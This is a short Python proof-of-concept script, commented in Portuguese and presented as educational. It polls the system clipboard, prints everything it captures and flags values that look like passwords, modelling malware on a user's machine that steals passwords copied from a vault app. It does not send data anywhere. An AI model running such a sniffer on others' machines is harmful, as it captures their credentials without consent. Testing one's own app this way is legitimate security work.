#!/usr/bin/env python3
"""Clipboard sniffer — PoC educacional (SOMENTE contra a propria app, local).

Fica lendo a area de transferencia e registra tudo que aparece — inclusive uma
senha copiada do cofre pelo botao "Copiar senha". Modela um malware/keylogger ja
rodando na maquina do usuario (o "cliente como elo fraco").

Stdlib apenas (tkinter) — nao instala nada. Ctrl+C para sair.
Uso:  python sniffer.py [--duration SEGUNDOS] [--poll SEGUNDOS]
"""
import argparse
import re
import time
import tkinter


def read_clipboard(root):
    try:
        return root.clipboard_get()
    except tkinter.TclError:
        return None  # vazio ou conteudo nao-texto


def looks_like_password(s):
    if not (8 <= len(s) <= 128) or " " in s:
        return False
    classes = sum(bool(re.search(p, s)) for p in (r"[a-z]", r"[A-Z]", r"\d", r"[^\w]"))
    return classes >= 3


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--duration", type=float, default=0, help="segundos (0 = infinito)")
    ap.add_argument("--poll", type=float, default=0.5, help="intervalo de leitura")
    args = ap.parse_args()

    root = tkinter.Tk()
    root.withdraw()
    print(f"[sniffer] observando o clipboard a cada {args.poll:g}s (Ctrl+C para sair)")
    start = time.monotonic()
    last = object()
    captured = 0
    try:
        while args.duration == 0 or time.monotonic() - start < args.duration:
            root.update()
            val = read_clipboard(root)
            if val != last:
                last = val
                stamp = time.strftime("%H:%M:%S")
                if val is None or val == "":
                    print(f"[{stamp}] clipboard limpo/vazio")
                else:
                    flag = "   <== PARECE SENHA (capturada!)" if looks_like_password(val) else ""
                    print(f"[{stamp}] capturado ({len(val)} chars): {val!r}{flag}")
                    captured += 1
            time.sleep(args.poll)
    except KeyboardInterrupt:
        pass
    print(f"[sniffer] fim. valores capturados: {captured}")


if __name__ == "__main__":
    main()
